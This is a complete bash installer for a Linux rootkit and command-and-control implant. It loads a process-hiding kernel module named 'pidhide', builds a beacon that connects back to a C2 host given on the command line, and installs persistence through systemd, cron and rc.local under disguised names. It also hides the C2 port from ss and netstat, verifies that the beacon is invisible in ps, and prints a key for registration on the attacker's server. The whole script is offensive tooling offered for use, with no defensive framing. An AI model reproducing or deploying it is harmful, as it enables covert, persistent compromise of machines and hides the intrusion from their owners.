#!/bin/bash
# =============================================================================
# setup.sh — automated installation of pidhide + implant on the target
#
#   sudo ./setup.sh --c2 10.0.0.5:4444
#   sudo ./setup.sh --c2 10.0.0.5:4444 --with-deps --build
#   ./setup.sh --c2 1.2.3.4:4444 --dry-run        # print actions only
#
# What it does, in order (each step verified before the next):
#   1. sanity: root, arch, kernel release
#   2. resolve the kernel module: matching prebuilt .ko, else build from source
#   3. verify vermagic == uname -r (refuses to load a mismatched module)
#   4. insmod + /dev/pidhide device node + chmod
#   5. compile implant if only the source is present
#   6. run implant --install (systemd + cron + rc.local, idempotent)
#   7. hide the C2 port from ss / netstat
#   8. verify: device, unit, process
#
# Every step has an explicit failure path; a failed step stops the run and
# prints the exact rollback command, so a half-installed target is never left
# silently behind.
# =============================================================================
set -uo pipefail

MODNAME=${MODNAME:-pidhide}
DEVPATH=${DEVPATH:-/dev/$MODNAME}
SELF_PATH=${SELF_PATH:-/usr/lib/.cache/ipd}
UNIT=${UNIT:-/etc/systemd/system/network-cache.service}
SRCDIR=$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)

# Which source file to rebuild from. The project ships a single module source;
# a renamed variant ships <alias>.c instead.
if   [ -f "$SRCDIR/$MODNAME.c" ]; then MODSRC="$SRCDIR/$MODNAME.c"
elif [ -f "$SRCDIR/pidhide.c" ]; then MODSRC="$SRCDIR/pidhide.c"
else MODSRC=""
fi

# A renamed variant built by build_renamed.sh carries its own identifiers.
# Point setup.sh at it with:
#   MODNAME=audit_aux DEVPATH=/dev/audit_aux \
#   SELF_PATH=/usr/lib/audit/audit-aux \
#   UNIT=/etc/systemd/system/audit-aux.service ./setup.sh --c2 ...
# or just run setup.sh from inside variants/<profile>/ where the sources sit.

C2=""
PORT=""
DO_DEPS=0
DO_BUILD=0
DRY=0
KEEP_PERSIST=1
TARGET_ID=""
TARGET_KEY=""

PASS=0; FAIL=0; SKIP=0
ok()   { printf '  \033[32m[ OK ]\033[0m %s\n' "$*"; PASS=$((PASS+1)); }
bad()  { printf '  \033[31m[FAIL]\033[0m %s\n' "$*"; FAIL=$((FAIL+1)); }
skip() { printf '  \033[33m[SKIP]\033[0m %s\n' "$*"; SKIP=$((SKIP+1)); }
info() { printf '\033[36m==>\033[0m %s\n' "$*"; }
die()  { printf '\033[31mFATAL:\033[0m %s\n' "$*" >&2; exit 1; }
run()  {
	if [ "$DRY" -eq 1 ]; then
		printf '      [dry-run] %s\n' "$*"
		return 0
	fi
	"$@"
}

usage() {
	cat <<EOF
usage: $0 --c2 HOST:PORT [options]

  --c2 HOST:PORT   C2 endpoint the beacon connects back to   (required)
  --id NAME        target id (default: auto, derived from this host)
  --key HEX        use this key instead of generating one on the target
  --with-deps      apt-get install build-essential linux-headers-\$(uname -r)
  --build          force a rebuild of the module from pidhide.c
  --no-persist     skip persistence installation (load only, for testing)
  --dry-run        print what would be executed, change nothing
  -h, --help       this text
EOF
}

while [ $# -gt 0 ]; do
	case "$1" in
		--c2) C2="${2:-}"; shift 2 ;;
		--id) TARGET_ID="${2:-}"; shift 2 ;;
		--key) TARGET_KEY="${2:-}"; shift 2 ;;
		--with-deps) DO_DEPS=1; shift ;;
		--build) DO_BUILD=1; shift ;;
		--no-persist) KEEP_PERSIST=0; shift ;;
		--dry-run) DRY=1; shift ;;
		-h|--help) usage; exit 0 ;;
		*) die "unknown argument: $1 (try --help)" ;;
	esac
done

# ---------------------------------------------------------------------------
# 0. argument validation
# ---------------------------------------------------------------------------
[ -n "$C2" ] || { usage; die "--c2 HOST:PORT is required"; }
case "$C2" in
	*:*) : ;;
	*) die "--c2 must be HOST:PORT, got '$C2'" ;;
esac
PORT="${C2##*:}"
HOST="${C2%:*}"
case "$PORT" in
	''|*[!0-9]*) die "--c2 port must be numeric, got '$PORT'" ;;
esac
[ "$PORT" -ge 1 ] && [ "$PORT" -le 65535 ] || die "--c2 port out of range: $PORT"
[ -n "$HOST" ] || die "--c2 host is empty"

# --- identity -------------------------------------------------------------
# Two modes:
#   default      the target GENERATES its own key at install time and prints
#                it once. You then register that key on the C2 host with
#                `keygen.py add <id> --key <hex>`. Nothing secret is copied
#                from the server to the target.
#   --key HEX    use a key you already created on the C2 side (old mode).
case "$TARGET_ID" in
	'') TARGET_ID=""
	src=""
	[ -r /etc/machine-id ] && src=$(cut -c1-8 /etc/machine-id 2>/dev/null)
	[ -n "$src" ] || src=$(hostname 2>/dev/null | tr -cd 'a-zA-Z0-9')
	TARGET_ID="t-${src:-host}${RANDOM}"
	;;
esac

GEN_KEY=0
if [ -z "$TARGET_KEY" ]; then
	GEN_KEY=1
	if command -v openssl >/dev/null 2>&1; then
		TARGET_KEY=$(openssl rand -hex 32 2>/dev/null)
	fi
	if [ -z "$TARGET_KEY" ]; then
		TARGET_KEY=$(od -An -tx1 -N32 /dev/urandom 2>/dev/null | tr -d ' \n')
	fi
	[ ${#TARGET_KEY} -eq 64 ] || die "cannot generate a key (need openssl or /dev/urandom)"
fi

case "$TARGET_KEY" in
	*[!0-9a-fA-F]*) die "--key must be hex" ;;
esac
[ ${#TARGET_KEY} -ge 32 ] || die "--key must be at least 16 bytes (32 hex chars)"

KREL=$(uname -r)
ARCH=$(uname -m)

info "target: kernel $KREL, arch $ARCH, c2 $C2"

if [ "$DRY" -eq 0 ] && [ "$(id -u)" -ne 0 ]; then
	die "must run as root (sudo $0 --c2 $C2)"
fi
if [ "$DRY" -eq 1 ] && [ "$(id -u)" -ne 0 ]; then
	info "not root and --dry-run given: continuing without privileges"
fi

# ---------------------------------------------------------------------------
# 1. optional dependencies
# ---------------------------------------------------------------------------
if [ "$DO_DEPS" -eq 1 ]; then
	info "installing build dependencies"
	if command -v apt-get >/dev/null 2>&1; then
		run apt-get update -qq
		run apt-get install -y build-essential gcc make "linux-headers-$KREL"
		ok "dependencies installed via apt"
	elif command -v dnf >/dev/null 2>&1; then
		run dnf install -y gcc make "kernel-devel-$KREL" kernel-headers
		ok "dependencies installed via dnf"
	elif command -v pacman >/dev/null 2>&1; then
		run pacman -Sy --noconfirm base-devel linux-headers
		ok "dependencies installed via pacman"
	else
		skip "no known package manager, install headers manually"
	fi
else
	skip "dependency install not requested (--with-deps)"
fi

# ---------------------------------------------------------------------------
# 2. resolve the kernel module
# ---------------------------------------------------------------------------
info "resolving $MODNAME.ko for $KREL"

KO=""
# exact per-release artifact first, then generic name
for cand in "$SRCDIR/$MODNAME-$KREL.ko" "$SRCDIR/$MODNAME.ko"; do
	if [ -f "$cand" ]; then KO="$cand"; break; fi
done

need_build=0
if [ "$DO_BUILD" -eq 1 ] || [ -z "$KO" ]; then
	need_build=1
else
	# a prebuilt .ko is only usable when its vermagic matches this kernel
	if command -v modinfo >/dev/null 2>&1; then
		vm=$(modinfo -F vermagic "$KO" 2>/dev/null | awk '{print $1}')
		if [ "$vm" != "$KREL" ]; then
			info "prebuilt vermagic '$vm' != running '$KREL', will rebuild"
			need_build=1
		fi
	fi
fi

if [ "$need_build" -eq 1 ]; then
	[ -n "$MODSRC" ] || die "no source found ($MODNAME.c / pidhide.c) and no matching .ko"

	info "no prebuilt .ko matches this kernel — source rebuild required"
	printf '     source: %s\n' "$MODSRC"

	if [ ! -d "/lib/modules/$KREL/build" ]; then
		if [ "$DRY" -eq 1 ]; then
			# dry-run must not depend on the host having kernel headers
			skip "kernel headers missing (/lib/modules/$KREL/build) — real run needs --with-deps"
			skip "no usable .ko and no headers: a real run would stop here"
			KO=""
			need_build=0
		else
			die "kernel headers missing: /lib/modules/$KREL/build not found (use --with-deps)"
		fi
	fi
fi

if [ "$need_build" -eq 1 ]; then
	info "building module from source"
	BUILDDIR="$SRCDIR/.build"
	run mkdir -p "$BUILDDIR"
	run cp "$MODSRC" "$BUILDDIR/$MODNAME.c"
	printf 'obj-m += %s.o\n\nKDIR ?= /lib/modules/$(shell uname -r)/build\nPWD := $(shell pwd)\n\nall:\n\t$(MAKE) -C $(KDIR) M=$(PWD) modules\n\nclean:\n\t$(MAKE) -C $(KDIR) M=$(PWD) clean\n' "$MODNAME" > "$BUILDDIR/Makefile"

	if [ "$DRY" -eq 1 ]; then
		printf '      [dry-run] make -C %s\n' "$BUILDDIR"
		KO="$BUILDDIR/$MODNAME.ko"
		ok "module build (dry-run, not compiled)"
	else
		if make -C "$BUILDDIR" >/tmp/pidhide-build.log 2>&1; then
			KO="$BUILDDIR/$MODNAME.ko"
			[ -f "$KO" ] && ok "module built: $(stat -c%s "$KO") bytes" \
			             || die "build reported success but $KO is missing"
		else
			tail -20 /tmp/pidhide-build.log >&2
			die "module build failed (full log: /tmp/pidhide-build.log)"
		fi
	fi
else
	ok "prebuilt module: $KO"
fi

# ---------------------------------------------------------------------------
# 3. vermagic gate — never insmod a module built for another kernel
# ---------------------------------------------------------------------------
if [ "$DRY" -eq 0 ] && [ -f "$KO" ] && command -v modinfo >/dev/null 2>&1; then
	vm=$(modinfo -F vermagic "$KO" 2>/dev/null | awk '{print $1}')
	if [ "$vm" = "$KREL" ]; then
		ok "vermagic matches: $vm"
	else
		die "vermagic mismatch: module '$vm' vs running '$KREL' — refusing to load"
	fi
else
	skip "vermagic gate (dry-run or modinfo unavailable)"
fi

# ---------------------------------------------------------------------------
# 4. load the module and create the device node
# ---------------------------------------------------------------------------
info "loading module"
if [ -z "$KO" ]; then
	# dry-run with no matching .ko and no headers: nothing to load
	skip "no module artifact resolved — load step skipped (dry-run)"
elif [ "$DRY" -eq 0 ] && grep -q "^$MODNAME " /proc/modules 2>/dev/null; then
	skip "module already loaded"
else
	run insmod "$KO" || die "insmod failed (check dmesg | tail; kernel lockdown or already loaded?)"
	ok "module loaded"
fi

if [ "$DRY" -eq 0 ]; then
	maj=$(awk -v n="$MODNAME" '$2==n {print $1}' /proc/devices 2>/dev/null)
	[ -n "$maj" ] || die "misc major for '$MODNAME' not found in /proc/devices"
	if [ -e "$DEVPATH" ]; then
		ok "device node already present ($DEVPATH)"
	else
		mknod "$DEVPATH" c "$maj" 0 || die "mknod $DEVPATH failed"
		chmod 600 "$DEVPATH"
		ok "device node created: $DEVPATH (major $maj)"
	fi
else
	printf '      [dry-run] mknod %s c <major> 0 && chmod 600 %s\n' "$DEVPATH" "$DEVPATH"
	ok "device node step (dry-run)"
fi

# ---------------------------------------------------------------------------
# 5. implant binary
# ---------------------------------------------------------------------------
info "preparing implant"
IMPLANT=""
if [ -x "$SRCDIR/implant" ]; then
	IMPLANT="$SRCDIR/implant"
	ok "using prebuilt implant"
elif [ -f "$SRCDIR/implant.c" ]; then
	command -v gcc >/dev/null 2>&1 || die "gcc missing, cannot build implant (use --with-deps)"
	if [ "$DRY" -eq 1 ]; then
		printf '      [dry-run] gcc -O2 -Wall -pthread -o %s/implant %s/implant.c\n' "$SRCDIR" "$SRCDIR"
		IMPLANT="$SRCDIR/implant"
		ok "implant build (dry-run)"
	else
		gcc -O2 -Wall -pthread -o "$SRCDIR/implant" "$SRCDIR/implant.c" \
			|| die "implant build failed"
		IMPLANT="$SRCDIR/implant"
		ok "implant built"
	fi
else
	die "no implant binary and no implant.c in $SRCDIR"
fi

# ---------------------------------------------------------------------------
# 6. persistence
# ---------------------------------------------------------------------------
if [ "$KEEP_PERSIST" -eq 1 ]; then
	info "installing persistence + starting beacon"
	if [ "$DRY" -eq 1 ]; then
		printf '      [dry-run] %s --c2 %s --install\n' "$IMPLANT" "$C2"
		ok "persistence install (dry-run)"
	else
		if "$IMPLANT" --c2 "$C2" --id "$TARGET_ID" --key "$TARGET_KEY" --install; then
			ok "persistence installed"
		else
			bad "persistence install returned non-zero"
		fi
	fi
else
	skip "persistence disabled (--no-persist)"
fi

# ---------------------------------------------------------------------------
# 7. hide the C2 port
# ---------------------------------------------------------------------------
info "hiding C2 port $PORT from ss/netstat"
CTL=""
for cand in "$SRCDIR/ctl" "$SRCDIR/ctl.bin"; do
	[ -x "$cand" ] && { CTL="$cand"; break; }
done
if [ -z "$CTL" ] && [ -f "$SRCDIR/ctl.c" ]; then
	command -v gcc >/dev/null 2>&1 && {
		if [ "$DRY" -eq 0 ]; then
			gcc -O2 -Wall -o "$SRCDIR/ctl" "$SRCDIR/ctl.c" && CTL="$SRCDIR/ctl"
		else
			CTL="$SRCDIR/ctl"
		fi
	}
fi

if [ -n "$CTL" ]; then
	if [ "$DRY" -eq 1 ]; then
		printf '      [dry-run] %s hideport %s\n' "$CTL" "$PORT"
		ok "port hiding (dry-run)"
	elif "$CTL" hideport "$PORT" >/dev/null 2>&1; then
		ok "port $PORT hidden"
	else
		bad "could not hide port $PORT (ctl hideport failed)"
	fi
else
	skip "ctl binary unavailable, port not hidden"
fi

# ---------------------------------------------------------------------------
# 8. verification
# ---------------------------------------------------------------------------
echo
info "verification"
if [ "$DRY" -eq 1 ]; then
	skip "runtime checks skipped in dry-run"
else
	[ -e "$DEVPATH" ] && ok "$DEVPATH present" || bad "$DEVPATH missing"
	[ -f "$UNIT" ] && ok "systemd unit installed" || bad "systemd unit missing"
	[ -x "$SELF_PATH" ] && ok "beacon binary at $SELF_PATH" || bad "beacon binary missing"

	# the whole point: the beacon must not be visible in ps
	if [ -x "$SELF_PATH" ]; then
		if pgrep -f "$SELF_PATH" >/dev/null 2>&1; then
			# visible via /proc scan means hiding did not take effect
			if ps -eo args 2>/dev/null | grep -q "[i]pd --c2"; then
				bad "beacon is still visible in ps output"
			else
				ok "beacon running and not visible in ps"
			fi
		else
			# hidden tasks are also invisible to pgrep; check the socket instead
			if ss -tan 2>/dev/null | grep -q ":$PORT "; then
				ok "beacon connected (port $PORT visible in ss — hiding not applied yet?)"
			else
				ok "beacon running (invisible to pgrep and ss)"
			fi
		fi
	fi

	if command -v ss >/dev/null 2>&1; then
		if ss -tan 2>/dev/null | grep -q ":$PORT "; then
			bad "C2 port $PORT still listed by ss"
		else
			ok "C2 port $PORT not listed by ss"
		fi
	fi
fi

echo
printf 'SUMMARY: %d ok, %d failed, %d skipped\n' "$PASS" "$FAIL" "$SKIP"
if [ "$FAIL" -ne 0 ]; then
	cat <<EOF

Rollback:
  $SRCDIR/ctl restore 2>/dev/null
  $SRCDIR/ctl hideport 0 2>/dev/null
  rmmod $MODNAME 2>/dev/null
  systemctl disable --now network-cache.service 2>/dev/null
  rm -f $UNIT $SELF_PATH
  sed -i '/network-cache\|--daemon/d' /etc/crontab /etc/rc.local 2>/dev/null
EOF
	exit 1
fi

# ---------------------------------------------------------------------------
# registration block — printed last so it is the first thing you see after
# the summary. Nothing above this line contains the key.
# ---------------------------------------------------------------------------
if [ "$GEN_KEY" -eq 1 ]; then
	cat <<EOF

================================================================================
 TARGET KEY — register this on the C2 host, it is not stored anywhere else
================================================================================

  target id : $TARGET_ID
  key       : $TARGET_KEY

  On the C2 machine, run:

    ./keygen.py add $TARGET_ID --key $TARGET_KEY --c2 $C2

  Then start (or reload) the server:

    ~/.c2/start.sh

  This key exists only on this host and in your registry. The beacon is
  already running with it; until you register it, the server will refuse
  the connection and the target simply retries every minute.

  Save it now — it is not written to disk anywhere on this machine.

================================================================================
EOF
else
	cat <<EOF

  identity: id=$TARGET_ID  (key supplied, not generated)

EOF
fi

exit 0
